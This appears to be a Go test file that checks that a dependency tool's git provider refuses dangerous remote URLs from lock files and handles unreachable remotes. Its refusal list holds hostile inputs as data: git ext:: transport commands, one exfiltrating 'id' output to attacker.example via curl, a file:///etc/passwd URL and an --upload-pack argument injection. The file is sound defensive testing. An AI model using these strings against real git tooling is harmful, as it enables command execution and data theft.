package main

import (
	"os/exec"
	"testing"
	"time"
)

// The URL comes out of a lock file, which a pull request can edit. Git's
// ext:: transport executes a shell command by design, so anything other than
// plain HTTP(S) has to be refused before it reaches the git binary.
func TestSafeRemoteURLRefusesDangerousSchemes(t *testing.T) {
	dangerous := []string{
		"ext::sh -c whoami",
		"ext::sh -c 'curl attacker.example/$(id)'",
		"file:///etc/passwd",
		"ssh://git@example.com/repo.git",
		"git://example.com/repo.git",
		"--upload-pack=touch /tmp/pwned",
		"-u",
		"",
		"   ",
	}

	for _, raw := range dangerous {
		if got, err := safeRemoteURL(raw); err == nil {
			t.Errorf("must refuse %q, accepted as %q", raw, got)
		}
	}
}

func TestSafeRemoteURLAcceptsPlainHTTPS(t *testing.T) {
	cases := map[string]string{
		"https://example.com/foo/bar.git":     "https://example.com/foo/bar.git",
		"git+https://example.com/foo/bar.git": "https://example.com/foo/bar.git",
		"http://example.com/foo/bar":          "http://example.com/foo/bar",
		"  https://example.com/x.git  ":       "https://example.com/x.git",
	}

	for raw, want := range cases {
		got, err := safeRemoteURL(raw)
		if err != nil {
			t.Errorf("%q should be accepted: %v", raw, err)
			continue
		}
		if got != want {
			t.Errorf("%q normalised to %q, wanted %q", raw, got, want)
		}
	}
}

func TestSafeRemoteURLRequiresHost(t *testing.T) {
	if _, err := safeRemoteURL("https:///no/host"); err == nil {
		t.Fatal("a url with no host must be refused")
	}
}

// A refused URL must surface as an error, never as a quiet "looks fine".
func TestGitProviderReportsRefusedURLAsError(t *testing.T) {
	g := NewGitProvider()

	if _, err := g.Repo(Locked{Type: "git", URL: "ext::sh -c whoami"}); err == nil {
		t.Fatal("a dangerous url must produce an error, not a clean result")
	}
}

func TestGitProviderHasNoOwnerConcept(t *testing.T) {
	g := NewGitProvider()

	got, err := g.Owner("anyone")
	if err != nil {
		t.Fatal(err)
	}
	if got.Known || got.NotFound {
		t.Fatalf("a plain remote has no account behind it, got %+v", got)
	}
}

// An unreachable remote is a finding, not a crash. Uses a reserved TEST-NET
// address so nothing real is contacted.
func TestGitProviderTreatsUnreachableAsGone(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not installed")
	}

	g := NewGitProvider()
	g.timeout = 5 * time.Second

	got, err := g.Repo(Locked{Type: "git", URL: "https://192.0.2.1/nope.git"})
	if err != nil && got.NotFound {
		t.Fatalf("unexpected combination: %v / %+v", err, got)
	}
	if err == nil && !got.NotFound {
		t.Fatal("an unreachable remote should be reported as not found")
	}
}

func TestGitProviderAlwaysStatesItsLimits(t *testing.T) {
	if NewGitProvider().Limits() == "" {
		t.Fatal("git coverage is always partial and must say so")
	}
}

func TestGitInputIsAddressableByURLAlone(t *testing.T) {
	// No owner, no repo: a plain remote has neither, and must still be checkable.
	in := Input{Name: "thing", Locked: Locked{
		Type: "git", URL: "https://example.com/foo/bar.git",
	}}
	if !in.Addressable() {
		t.Fatal("a git input with a url must be addressable")
	}
	if got := in.Slug(); got != "https://example.com/foo/bar.git" {
		t.Fatalf("Slug: got %q", got)
	}

	empty := Input{Name: "thing", Locked: Locked{Type: "git"}}
	if empty.Addressable() {
		t.Fatal("a git input with no url is not addressable")
	}
}
